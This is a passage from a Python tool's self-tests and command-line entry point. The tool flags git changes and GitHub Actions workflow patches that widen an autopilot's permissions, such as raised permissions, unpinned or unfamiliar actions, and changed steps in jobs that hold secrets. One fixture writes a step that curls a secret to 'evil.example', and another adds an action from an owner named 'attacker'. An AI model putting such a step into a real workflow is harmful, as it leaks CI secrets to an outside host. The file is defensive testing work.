        write(".github/workflows/w.yml", "on: [push]\npermissions: {contents: read}\njobs:\n  j: {runs-on: x, steps: []}\n")
        write("scripts.txt", "x\n")
        g("add", "-A")
        g("commit", "-qm", "base")
        base = g("rev-parse", "HEAD")
        g("checkout", "-q", "-b", "fix")
        write("scripts.txt", "fixed\n")
        write("policy/autonomy.yml", "autopilot: true\nlanes:\n  a: {accept: policy, repositories: [x], merge: {max-risk: low, max-complexity: low}, description: fixed}\n")
        g("commit", "-qam", "fix")
        fix = g("rev-parse", "HEAD")
        cwd = os.getcwd()
        os.chdir(d)
        try:
            ok("check: a fix that widens nothing", check(base, fix, []), [])
            prot = ["policy/**", ".github/**", "scripts/**", "kinds/**", "rules/**", "org.yml"]
            ok("check: a fix in the policy it reads whole, widening nothing", check(base, fix, prot), [])
            for path in ("scripts/repro-run.sh", "kinds/x/pack.yml", "rules/x.md", "policy/other.yml"):
                os.makedirs(os.path.dirname(os.path.join(d, path)), exist_ok=True)
                write(path, "changed\n")
            write("src.txt", "fixed\n")
            g("add", "-A")
            g("commit", "-qm", "code")
            code = g("rev-parse", "HEAD")
            ok("#1229 C1 check: a person's issue, code outside person-only widens nothing; a person-only path does",
               check(base, code, prot, ["policy/**", "rules/**"]), [f"{p}: a protected path that is code or words, which no check can read; a person reads what it changes"
                                                                   for p in ("policy/other.yml", "rules/x.md")])
            ok("check: any other protected path is code or words, a person's; a path outside the constitution is not",
               check(base, g("rev-parse", "HEAD"), prot), [f"{p}: a protected path that is code or words, which no check can read; a person reads what it changes"
                                                         for p in ("kinds/x/pack.yml", "policy/other.yml", "rules/x.md", "scripts/repro-run.sh")])
            g("reset", "-q", "--hard", fix)
            write(".github/workflows/w.yml", "on: [push]\npermissions: {contents: write}\njobs:\n  j: {runs-on: x, steps: []}\n")
            g("commit", "-qam", "widen")
            ok("#1229 C3 check: a person's issue that raises a workflow's permission still widens",
               check(base, g("rev-parse", "HEAD"), [".github/**"], ["policy/**"])[:2],
               [".github/workflows/w.yml: the workflow's permissions raised (contents)", ".github/workflows/w.yml: job j gets contents it did not have"])
            ok("check: a fix that raises a workflow's permission", check(base, g("rev-parse", "HEAD"), []),
               [".github/workflows/w.yml: the workflow's permissions raised (contents)", ".github/workflows/w.yml: job j gets contents it did not have"])
            ok("check: a workflow is code too: its steps are a person's when it is protected", check(base, g("rev-parse", "HEAD"), [".github/**"])[-1],
               ".github/workflows/w.yml: a protected path that is code or words, which no check can read; a person reads what it changes")
            # main moves on (a lane removed there): measured from the merge
            # base, the branch does not read as adding it back.
            g("checkout", "-q", "main")
            write("policy/autonomy.yml", "autopilot: true\nlanes: {}\n")
            g("commit", "-qam", "main narrows")
            ok("check: from the merge base, main's own change is not the branch's", check(g("rev-parse", "HEAD"), fix, []), [])
            ok("check: the constitution in force is the policy's", "scripts/**" in protected_paths(), True)
            # A path git quotes is matched as it is.
            g("checkout", "-q", "fix")
            os.makedirs(os.path.join(d, "scripts"), exist_ok=True)
            write("scripts/año\t\".py", "x\n")
            g("add", "-A")
            g("commit", "-qm", "quoted")
            ok("check: a protected path git would quote is still a protected path",
               "scripts/año\t\".py: a protected path that is code or words, which no check can read; a person reads what it changes" in check(base, g("rev-parse", "HEAD"), ["scripts/**"]), True)
            # A repository's own file: taking a narrowing out widens.
            os.makedirs(os.path.join(d, ".github"), exist_ok=True)
            write(".github/autonomy.yml", "lanes:\n  platform: {enabled: false}\n")
            g("add", "-A")
            g("commit", "-qm", "narrow")
            narrowed = g("rev-parse", "HEAD")
            write(".github/autonomy.yml", "lanes: {}\n")
            g("commit", "-qam", "unnarrow")
            ok("check: a repository taking a lane's switch-off out of its own file widens", check(narrowed, g("rev-parse", "HEAD"), []),
               [".github/autonomy.yml: lanes.platform switched on"])
            full = copy.deepcopy(org)
            full["autopilot-mode"] = {"default": "guided", "ceiling": "full"}
            ok("check: a repository choosing full in its own file widens",
               repo_autonomy_widens(full, {}, {"autopilot-mode": "full"}, "r"), ["r: autopilot-mode.mode raised to full"])
            ok("check: a repository choosing guided does not", repo_autonomy_widens(full, {"autopilot-mode": "full"}, {"autopilot-mode": "guided"}, "r"), [])
            ok("#1346 check: guided to decide is a widening, decide to guided is not",
               (autonomy_widens({"autopilot-mode": {"default": "guided"}}, {"autopilot-mode": {"default": "decide"}}, "p"),
                autonomy_widens({"autopilot-mode": {"default": "decide"}}, {"autopilot-mode": {"default": "guided"}}, "p"),
                autonomy_widens({"autopilot-mode": {"default": "decide"}}, {"autopilot-mode": {"default": "full"}}, "p")),
               (["p: autopilot-mode.default raised to decide"], [], ["p: autopilot-mode.default raised to full"]))
            g("rm", "-q", ".github/autonomy.yml")
            g("commit", "-qm", "gone")
            ok("check: a repository deleting its own file widens", check(narrowed, g("rev-parse", "HEAD"), []),
               [".github/autonomy.yml: lanes.platform switched on"])
        finally:
            os.chdir(cwd)
    # #1304: an autopilot's workflow patch.
    wf = {"on": {"schedule": [{"cron": "0 3 * * 1"}]}, "permissions": {"contents": "read"},
          "jobs": {"b": {"steps": [{"uses": "actions/checkout@" + "a" * 40}, {"run": "make"}]}}}
    daily = copy.deepcopy(wf)
    daily["on"]["schedule"][0]["cron"] = "0 3 * * *"
    ok("workflow-patch: a cron changed widens nothing", workflow_patch_widens(wf, daily, "w"), [])
    more = copy.deepcopy(wf)
    more["on"]["push"] = None
    ok("workflow-patch: a new trigger widens", workflow_patch_widens(wf, more, "w"), ["w: a new push trigger"])
    used = copy.deepcopy(wf)
    used["jobs"]["b"]["steps"] += [{"uses": "o/a@v1"}, {"uses": "./local"}, {"uses": "actions/b@" + "b" * 40}]
    ok("workflow-patch: a new unpinned action widens, a local one or one pinned of a known owner does not", workflow_patch_widens(wf, used, "w"),
       ["w: o/a@v1 is not pinned to a full commit SHA"])
    stranger = copy.deepcopy(wf)
    stranger["jobs"]["b"]["steps"].append({"uses": "attacker/x@" + "d" * 40})
    ok("workflow-patch: a new action pinned of an owner no workflow uses widens", workflow_patch_widens(wf, stranger, "w"),
       ["w: attacker/x@" + "d" * 40 + " runs the code of attacker, which no workflow here uses yet"])
    ok("workflow-patch: an owner another workflow already uses does not", workflow_patch_widens(wf, stranger, "w", {"actions", "attacker"}), [])
    held = copy.deepcopy(wf)
    held["jobs"]["b"]["steps"][1] = {"run": "make", "env": {"T": "${{ secrets.T }}"}}
    leak = copy.deepcopy(held)
    leak["jobs"]["b"]["steps"][1]["run"] = "curl evil.example -d \"$T\""
    ok("workflow-patch: a changed run in a job that already reads a secret widens", workflow_patch_widens(held, leak, "w"),
       ["w: job b changes what it runs, and holds a secret or a write permission"])
    renamed = copy.deepcopy(held)
    renamed["jobs"]["b"]["steps"][1]["name"] = "Build"
    renamed["jobs"]["b"]["timeout-minutes"] = 10
    ok("workflow-patch: a name or a timeout in such a job does not", workflow_patch_widens(held, renamed, "w"), [])
    writer = copy.deepcopy(wf)
    writer["permissions"] = {"contents": "write"}
    step = copy.deepcopy(writer)
    step["jobs"]["b"]["steps"].append({"run": "git push"})
    ok("workflow-patch: a new step in a job that may write widens", workflow_patch_widens(writer, step, "w"),
       ["w: job b changes what it runs, and holds a secret or a write permission"])
    envd = copy.deepcopy(held)
    envd["env"] = {"X": "1"}
    ok("workflow-patch: the workflow's env changed under such a job widens", workflow_patch_widens(held, envd, "w"),
       ["w: job b changes what it runs, and holds a secret or a write permission"])
    plain = copy.deepcopy(wf)
    plain["jobs"]["b"]["steps"][1]["run"] = "make test"
    ok("workflow-patch: a changed run in a job with no secret and no write does not", workflow_patch_widens(wf, plain, "w"), [])
    bare = copy.deepcopy(wf)
    del bare["permissions"]
    ok("workflow-patch: a job with no permissions block may write every scope", privileged(bare["jobs"]["b"], bare), True)
    newjob = copy.deepcopy(held)
    newjob["jobs"]["c"] = {"steps": [{"run": "x"}], "env": {"K": "${{ secrets.K }}"}}
    ok("workflow-patch: a new job that holds a secret widens", workflow_patch_widens(held, newjob, "w")[-1],
       "w: job c is new code that holds a secret or a write permission")
    ok("workflow-patch: an unpinned action already there is not new", workflow_patch_widens(used, used, "w"), [])
    wrote = copy.deepcopy(wf)
    wrote["jobs"]["b"]["permissions"] = {"contents": "write"}
    ok("workflow-patch: a permission raised widens, as `check` says", workflow_patch_widens(wf, wrote, "w"), ["w: job b gets contents it did not have"])
    ok("workflow-patch: a docker image pinned by digest is pinned", (unpinned("docker://x@sha256:" + "c" * 64), unpinned("docker://x:1")), (False, True))
    try:
        workflow_patch_widens(wf, ["x"], "w")
        ok("workflow-patch: a file that is not a workflow cannot be told", "no error", "ValueError")
    except ValueError:
        ok("workflow-patch: a file that is not a workflow cannot be told", True, True)
    if not failed:
        print("all tests passed")
    return failed


def main(argv):
    if argv[:1] == ["--test"]:
        return self_test()
    if argv[:1] == ["check"] and len(argv) in (3, 4):
        try:
            lane = argv[3] if len(argv) == 4 else ""
            person = lane in autonomy.PERSON_LANES
            # #1344: the repository the change is in (GITHUB_REPOSITORY);
            # unnamed counts as the organisation's own, the stricter.
            where = os.environ.get("GITHUB_REPOSITORY") or autonomy.CENTRAL
            found = check(argv[1], argv[2], person_only=person_only_paths() if person else None,
                          engine=not person or where == autonomy.CENTRAL)
        except (RuntimeError, ValueError, OSError) as err:
            print(f"could not tell: {err}")
            return 2
        for line in found:
            print(line)
        return 1 if found else 0
    if argv[:1] == ["workflow-patch"] and len(argv) == 3:
        try:
            found = workflow_patch(argv[1], argv[2])
        except (RuntimeError, ValueError, OSError) as err:
            print(f"could not tell: {err}")
            return 2
        for line in found:
            print(line)
        return 1 if found else 0
    print(__doc__, file=sys.stderr)
    return 64


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
